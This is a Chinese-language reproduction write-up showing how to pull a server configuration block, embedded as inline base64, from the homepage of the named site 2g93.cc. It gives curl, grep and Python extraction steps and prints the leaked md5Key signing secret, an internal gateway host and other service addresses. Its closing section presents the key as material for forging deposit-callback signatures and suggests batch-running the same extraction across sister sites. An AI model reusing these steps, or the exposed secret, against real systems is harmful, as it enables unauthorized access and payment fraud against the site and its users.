# 2g93.cc 主站 SvelteKit SSR 内联 base64 配置块 → 硬编码 md5Key / 内部网关 / 全套第三方配置泄露

## 原理
SvelteKit SSR（响应头 `x-sveltekit-page: true`）把完整运行时 env 配置以 `window._d("<base64>")` 内联块随首页 HTML 下发（页面侧 atob 解码后注入）。任何匿名访客 GET 首页即可拿到服务端配置全集，包括硬编码验签密钥、内部网关主机、第三方服务地址——这是一层"非源码不可见"的混淆，不是保密措施。

## 前置条件
- 无需账号 / 登录态 / 任何交互，匿名 GET 即可
- 目标使用同模板：SSR 正文含 `window._d("<超长 base64>")`

## 复现步骤

### 1. 抓首页，确认内联块存在
```bash
curl -s -k -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" https://2g93.cc/ -o root.html
grep -o 'window\._d(' root.html | head
```
判据：HTTP 200，text/html；HTML 中出现 `window._d("CiAgPGJvZHkgY2xhc3M9...")`，内含约 26 万字符（实测 263,364）的 base64 块；响应头 `server: nginx`、`x-sveltekit-page: true`、`x-req-id: ...`。

### 2. 提取 base64 并解码
```bash
python3 - <<'PY'
import re, base64
html = open('root.html', encoding='utf-8', errors='ignore').read()
m = re.search(r'_d\("([A-Za-z0-9+/=]+)"\)', html)
data = base64.b64decode(m.group(1))
open('root_decoded.html', 'wb').write(data)
print(len(m.group(1)), len(data))
PY
```
判据：base64 长度 ~263,364、解码 ~197,281 字节；解码文本中出现完整 env 配置对象。实测（2g93.cc，2026-11-09）：
```
env:{tenant:"2GAMXPJ",apiUrl:"http://live-app-gateway-h5.lj-prod",apiImUrl:"https://nim.4pgis65h.cc",
md5Key:"ruanjie2018@jlj34ij34lkj?d30RJcaipiao",imgUrl:"https://d1amlg258182v0.cloudfront.net",
flutterUrl:"https://boidhfg.y5ulv9rd.com",imSocketUrl:"wss://chat-ws.rgcp690x.cc",socketUrl:"/clientws",
agoraKey:"control channelaed5bb8aa84c5f965700111202caa3",
maintainUrl:"https://1e3np4.ey8n6zxo.com/chatwindow.aspx?siteId=65002253&planId=f25b8404-88bc-46a6-94cc-7de2b9adcac1",
ui:"2GAMXPJ",theme:"blackGold",apiChatUrl:"https://gw2g.fo18f14.cc",dcUrl:"https://tyzx-prod.9razz18a.cc"}
```
md5Key 在解码文档中重复出现 2 次。

### 3. 排除"设计公开 key"口径（确认是服务端密钥泄露）
```bash
# 下载全部前端 chunk（/_app/immutable/ 下 107 个）后：
grep -ohE '.{120}md5Key.{200}' chunks/*.js
# 支付签名关键词普查：
grep -rE 'returnUrl|payNotify|payCallback|trade_status|sign_type|merchant' chunks/
```
判据：md5Key 全部 chunk 唯一命中仅 `_app_immutable_chunks_DXObjdhf.js` 里的 `const{tenant:l,md5Key:Z,socketUrl:_,...}=t.data`（解构透传，无任何签名/支付/回调消费点）；returnUrl/payNotify/payCallback/trade_status/sign_type/merchant 全部 0 命中 → 该 key 前端零消费，属服务端用途的硬编码密钥泄露。

## 失败时的常见原因
- 页面无 window._d：目标换了模板/构建 → 改试 grep `atob(`、`__sveltekit`、`JSON.parse(` 等 SSR 注入形态
- 提取正则不命中：base64 可能被拆成多次 _d() 调用或带转义 → 放宽正则、逐段拼接
- 解码后乱码/过短：内联块可能 zlib/gzip 后再 base64 → 按 magic bytes 二次解压
- md5Key 在前端存在签名/回调消费点：则不能按服务端密钥泄露定性，需另行评估

## 价值
- 硬编码 md5Key（疑似服务端 MD5 验签密钥）+ 内部网关主机 live-app-gateway-h5.lj-prod（非公网 DNS 命名）+ tenant/ui 标识 → 伪造入金链路（回调验签伪造、签名复用）的密钥素材收集起点
- 同模板站群其他站点可直接复用同一提取流程（匿名、零交互、可脚本化批量跑）